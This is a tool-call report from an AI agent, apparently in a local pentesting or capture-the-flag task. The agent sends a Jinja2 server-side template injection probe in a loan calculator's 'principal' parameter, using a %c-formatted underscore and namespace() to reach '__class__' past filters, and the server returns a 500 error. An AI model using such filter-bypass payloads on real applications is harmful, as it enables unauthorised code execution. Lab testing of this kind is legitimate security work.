# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-15
- **Identifier**: namespace_class_chain_probe
- **Call ID**: 3JDSxVqEOmNfYeuRIyzcdY65elR

## Parameters

Parameter generation took **199.58s**

### Raw AI Response

``````````
{"@action": "call-tool", "identifier": "namespace_class_chain_probe", "call_expectations": "~5s; 若200输出49则namespace构造成功且%mod返回空字符串; 若500则%mod对namespace对象不可用; 若400输出非数字则namespace有可打印repr", "params": {"headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI", "https": "auto", "keyword": "loan_principal", "method": "GET", "query-params": "principal={%set u='%c'%95%}{%set ns=namespace()%}{%print(ns%(u+'class'))%}&payment=212.47&term=60", "redirect-times": 0, "show-request": "no", "timeout": 10, "url": "http://127.0.0.1:32848/total_loan_payments"}}
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
query-params: principal={%set u='%c'%95%}{%set ns=namespace()%}{%print(ns%(u+'class'))%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (414 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25set+ns%3Dnamespace%28%29%25%7D%7B%25print%28ns%25%28u%2B%27class%27%29%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 385ns, connect: 410.117µs, server: 14.124306ms, total: 15.506103ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-3259720113.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 06:29:55 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching keyword pattern: loan_principal
``````````

## STDERR

(empty)
